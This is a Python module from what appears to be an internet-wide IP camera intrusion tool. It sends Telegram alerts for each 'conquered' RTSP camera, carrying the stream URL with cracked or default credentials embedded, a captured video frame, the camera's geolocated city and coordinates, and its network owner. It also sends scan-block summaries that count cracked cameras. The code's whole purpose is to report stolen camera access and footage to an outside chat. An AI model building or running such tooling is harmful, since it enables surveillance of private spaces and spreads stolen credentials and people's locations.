"""
workers/notifier.py — Telegram conquest notifications with GeoIP enrichment.

Configured via .env:
    BOT_TG_TK           Telegram bot token  (leave empty to disable)
    CHAT_TG_ID          Target chat / channel / group ID
    GEOIP_MMDB_PATH     Path to GeoLite2-City.mmdb  (default: data/GeoLite2-City.mmdb)
    GEOIP_ASN_MMDB_PATH Path to GeoLite2-ASN.mmdb   (optional, for AS number)

Sends a photo if a frame was captured, otherwise a text message.
Caption / message is formatted in HTML for Telegram.
"""

import asyncio
import io
import json
import re
import urllib.request
import urllib.error
from datetime import datetime, timezone
from pathlib import Path

from config import cfg
from workers.logger import log
from workers.brand  import detect_brand as _detect_brand_fn

W = "NOTIFY"

# ── GeoIP ──────────────────────────────────────────────────────────────────────
_geo_city   = None
_geo_asn    = None
_geo_ready  = False


def _init_geo() -> None:
    global _geo_city, _geo_asn, _geo_ready
    if _geo_ready:
        return
    _geo_ready = True

    try:
        import geoip2.database  # type: ignore
    except ImportError:
        log(W, "WARN", "geoip2 not installed — geo lookup disabled")
        return

    city_path = Path(cfg.GEOIP_MMDB_PATH)
    if city_path.exists():
        try:
            _geo_city = geoip2.database.Reader(str(city_path))
            log(W, "INFO", f"GeoIP City: {city_path.name}")
        except Exception as exc:
            log(W, "WARN", f"GeoIP City load failed: {exc}")
    else:
        log(W, "WARN", f"GeoLite2-City not found at {city_path}")

    asn_path = Path(cfg.GEOIP_ASN_MMDB_PATH)
    if asn_path.exists():
        try:
            _geo_asn = geoip2.database.Reader(str(asn_path))
            log(W, "INFO", f"GeoIP ASN:  {asn_path.name}")
        except Exception as exc:
            log(W, "WARN", f"GeoIP ASN load failed: {exc}")


def _geo_lookup(ip: str) -> dict:
    _init_geo()
    out: dict = {}

    if _geo_city:
        try:
            r = _geo_city.city(ip)
            out["country"]     = r.country.name or ""
            out["country_iso"] = r.country.iso_code or ""
            out["city"]        = r.city.name or ""
            out["region"]      = r.subdivisions.most_specific.name or ""
            if r.location.latitude is not None:
                out["lat"] = round(r.location.latitude,  4)
                out["lon"] = round(r.location.longitude, 4)
            out["tz"]          = r.location.time_zone or ""
        except Exception:
            pass

    if _geo_asn:
        try:
            r = _geo_asn.asn(ip)
            out["asn"]     = r.autonomous_system_number
            out["asn_org"] = r.autonomous_system_organization or ""
        except Exception:
            pass

    return out


def _detect_brand(entry: dict) -> str:
    """Thin wrapper around workers.brand.detect_brand for entry dicts."""
    creds = entry.get("creds") or {}
    return _detect_brand_fn(
        server=entry.get("server")     or "",
        url   =entry.get("stream_url") or "",
        realm =entry.get("realm")      or "",
        user  =creds.get("user",  ""),
        pwd   =creds.get("password", ""),
    )


# ── Message builder ────────────────────────────────────────────────────────────
def _build_message(entry: dict, geo: dict) -> str:
    ip      = entry["ip"]
    port    = entry["port"]
    source  = entry["source"]
    url     = entry["stream_url"]
    creds      = entry.get("creds")
    server     = entry.get("server") or "—"
    realm      = entry.get("realm") or "—"
    media_type = entry.get("media_type", "")
    ts_raw     = entry.get("ts", "")

    # full RTSP URL with embedded credentials
    if creds and creds.get("user") is not None:
        u = creds["user"]
        p = creds.get("password", "")
        rtsp_url = url.replace("rtsp://", f"rtsp://{u}:{p}@", 1)
    else:
        rtsp_url = url

    # source label
    src_label = {
        "validate": "Open Stream",
        "passfuzz": "Default Credentials",
        "pathfuzz": "Path Discovery",
    }.get(source, source)

    # geo block
    if geo:
        parts   = [p for p in [geo.get("city"), geo.get("region"), geo.get("country")] if p]
        location = " · ".join(parts) if parts else "Unknown"
        iso      = geo.get("country_iso", "")
        flag     = "".join(chr(0x1F1E6 + ord(c) - ord("A")) for c in iso.upper()) if len(iso) == 2 else ""

        geo_lines = [f"{flag} <b>{location}</b>"]
        if "lat" in geo:
            geo_lines.append(f"📍 {geo['lat']}°, {geo['lon']}°")
        if "asn" in geo:
            geo_lines.append(f"🏢 AS{geo['asn']} · {geo.get('asn_org', '')}")
        if geo.get("tz"):
            geo_lines.append(f"🕐 TZ: {geo['tz']}")
        geo_block = "\n".join(geo_lines)
    else:
        geo_block = "🌍 Geo unavailable"

    # credential line
    if creds:
        u = creds.get("user", "")
        p = creds.get("password", "")
        cred_line = f"🔑 <code>{u}:{p}</code>"
    else:
        cred_line = "🔓 Open — no authentication required"

    # confirm label
    if "video" in media_type or "audio" in media_type:
        if source == "passfuzz":
            confirm = "Auth cracked + SDP ✓"
        elif source == "pathfuzz":
            confirm = "Path found + SDP ✓"
        else:
            confirm = "SDP confirmed ✓"
    elif source == "passfuzz":
        confirm = "Auth cracked (no SDP)"
    elif source == "pathfuzz":
        confirm = "Path found (no SDP)"
    else:
        confirm = "Open — no SDP detected"

    # timestamp
    try:
        dt = datetime.fromisoformat(ts_raw.replace("Z", "+00:00"))
        ts_str = dt.strftime("%Y-%m-%d %H:%M:%S UTC")
    except Exception:
        ts_str = ts_raw[:19]

    brand = _detect_brand(entry)

    lines = [
        "🎯 <b>RTSP Camera Conquered</b>",
        "",
        f"📡 <code>{rtsp_url}</code>",
        "",
        geo_block,
        "",
        "📋 <b>Camera Info</b>",
        f"├ Brand   : {brand}",
        f"├ Source  : {src_label}",
        f"├ Media   : {media_type or '—'}",
        f"├ Confirm : {confirm}",
        f"├ Server  : {server}",
        f"├ Port    : {port}",
        f"└ Realm   : {realm}",
        "",
        cred_line,
        "",
        f"⏱ {ts_str}",
    ]
    return "\n".join(lines)


# ── Telegram HTTP ──────────────────────────────────────────────────────────────
def _tg_message(token: str, chat_id: str, text: str) -> bool:
    url  = f"https://api.telegram.org/bot{token}/sendMessage"
    body = json.dumps({
        "chat_id":                  chat_id,
        "text":                     text,
        "parse_mode":               "HTML",
        "disable_web_page_preview": True,
    }).encode("utf-8")
    req = urllib.request.Request(
        url, data=body,
        headers={"Content-Type": "application/json"}
    )
    for attempt in range(3):
        try:
            with urllib.request.urlopen(req, timeout=15):
                return True
        except urllib.error.HTTPError as exc:
            detail = exc.read().decode("utf-8", errors="replace")
            if exc.code == 429:
                import time, re
                wait = int(re.search(r'"retry_after":(\d+)', detail).group(1)) + 1 if re.search(r'"retry_after":(\d+)', detail) else 20
                log(W, "WARN", f"Telegram flood limit — waiting {wait}s")
                time.sleep(wait)
                continue
            log(W, "ERROR", f"sendMessage HTTP {exc.code}: {detail[:300]}")
            break
        except Exception as exc:
            log(W, "ERROR", f"sendMessage: {exc}")
            break
    return False


def _tg_photo(token: str, chat_id: str, photo_path: str, caption: str) -> bool:
    url      = f"https://api.telegram.org/bot{token}/sendPhoto"
    boundary = "RaptorMPBoundary9z"

    buf = io.BytesIO()

    def _field(name: str, value, *, ctype: str | None = None, fname: str | None = None):
        buf.write(f"--{boundary}\r\n".encode())
        disp = f'Content-Disposition: form-data; name="{name}"'
        if fname:
            disp += f'; filename="{fname}"'
        buf.write((disp + "\r\n").encode())
        if ctype:
            buf.write(f"Content-Type: {ctype}\r\n".encode())
        buf.write(b"\r\n")
        buf.write(value if isinstance(value, bytes) else str(value).encode("utf-8"))
        buf.write(b"\r\n")

    _field("chat_id",    chat_id)
    _field("parse_mode", "HTML")
    _field("caption",    caption[:1024])          # Telegram caption limit
    _field("photo", Path(photo_path).read_bytes(), ctype="image/jpeg", fname="frame.jpg")
    buf.write(f"--{boundary}--\r\n".encode())

    req = urllib.request.Request(
        url, data=buf.getvalue(),
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"}
    )
    for attempt in range(3):
        try:
            with urllib.request.urlopen(req, timeout=30):
                return True
        except urllib.error.HTTPError as exc:
            detail = exc.read().decode("utf-8", errors="replace")
            if exc.code == 429:
                import time, re
                wait = int(re.search(r'"retry_after":(\d+)', detail).group(1)) + 1 if re.search(r'"retry_after":(\d+)', detail) else 20
                log(W, "WARN", f"Telegram flood limit — waiting {wait}s")
                time.sleep(wait)
                continue
            log(W, "ERROR", f"sendPhoto HTTP {exc.code}: {detail[:300]}")
            return _tg_message(token, chat_id, caption)
        except Exception as exc:
            log(W, "ERROR", f"sendPhoto: {exc}")
            return _tg_message(token, chat_id, caption)
    return False


# ── Block summary ─────────────────────────────────────────────────────────────
def _build_block_summary(
    cidr: str,
    asn_info: str,
    elapsed_s: float,
    block_open: int,
    block_hits: int,
    to_pct: float,
    rate: float,
    stats: dict,
    uptime_s: float,
) -> str:
    sc = stats.get("scout",    {})
    va = stats.get("validate", {})
    pf = stats.get("pathfuzz", {})
    pw = stats.get("passfuzz", {})
    ix = stats.get("index",    {})

    def _fmt_uptime(s: float) -> str:
        s = int(s)
        h, r = divmod(s, 3600)
        m, s = divmod(r, 60)
        return f"{h}:{m:02d}:{s:02d}"

    lines = [
        f"📡 <b>Block done</b>  <code>{cidr}</code>",
        f"🏢 {asn_info}" if asn_info else "",
        "",
        f"⚡ {rate:.0f} IP/s  ·  {elapsed_s:.0f}s  ·  {to_pct:.0f}% timeout",
        f"🔍 open={block_open}  hits={block_hits}",
        "",
        "<b>Pipeline totals</b>",
        f"  SCOUT     blocks={sc.get('blocks',0)}  probed={sc.get('total',0):,}  hits={sc.get('hits',0)}",
        f"  VALIDATE  total={va.get('total',0)}  200={va.get('200',0)}  401={va.get('401',0)}  down={va.get('down',0)}",
        f"  PATHFUZZ  total={pf.get('total',0)}  found={pf.get('found200',0)}  nopath={pf.get('nopath',0)}",
        f"  PASSFUZZ  total={pw.get('total',0)}  cracked={pw.get('cracked',0)}  nocreds={pw.get('nocreds',0)}",
        f"  INDEX     conquered={ix.get('total',0)}",
        "",
        f"⏱ uptime {_fmt_uptime(uptime_s)}",
    ]
    return "\n".join(l for l in lines if l is not None)


async def notify_block_done(
    cidr: str,
    asn_info: str,
    elapsed_s: float,
    block_open: int,
    block_hits: int,
    to_pct: float,
    rate: float,
    stats: dict,
    uptime_s: float,
) -> None:
    """Send a block-completion summary to Telegram. No-op if not configured."""
    token   = cfg.BOT_TG_TK
    chat_id = cfg.CHAT_TG_ID
    if not token or not chat_id:
        return
    msg = _build_block_summary(
        cidr, asn_info, elapsed_s, block_open, block_hits,
        to_pct, rate, stats, uptime_s,
    )
    await asyncio.to_thread(_tg_message, token, chat_id, msg)


# ── Public API ─────────────────────────────────────────────────────────────────
async def notify_conquest(entry: dict) -> None:
    """Send a Telegram notification for a conquered camera. No-op if not configured."""
    token   = cfg.BOT_TG_TK
    chat_id = cfg.CHAT_TG_ID
    if not token or not chat_id:
        return

    geo = await asyncio.to_thread(_geo_lookup, entry["ip"])
    msg = _build_message(entry, geo)

    frame = entry.get("frame")
    if frame and Path(frame).exists():
        ok = await asyncio.to_thread(_tg_photo, token, chat_id, str(frame), msg)
    else:
        ok = await asyncio.to_thread(_tg_message, token, chat_id, msg)

    if ok:
        log(W, "SENT", f"{entry['ip']}:{entry['port']}  {'[+frame]' if frame else '[text]'}")
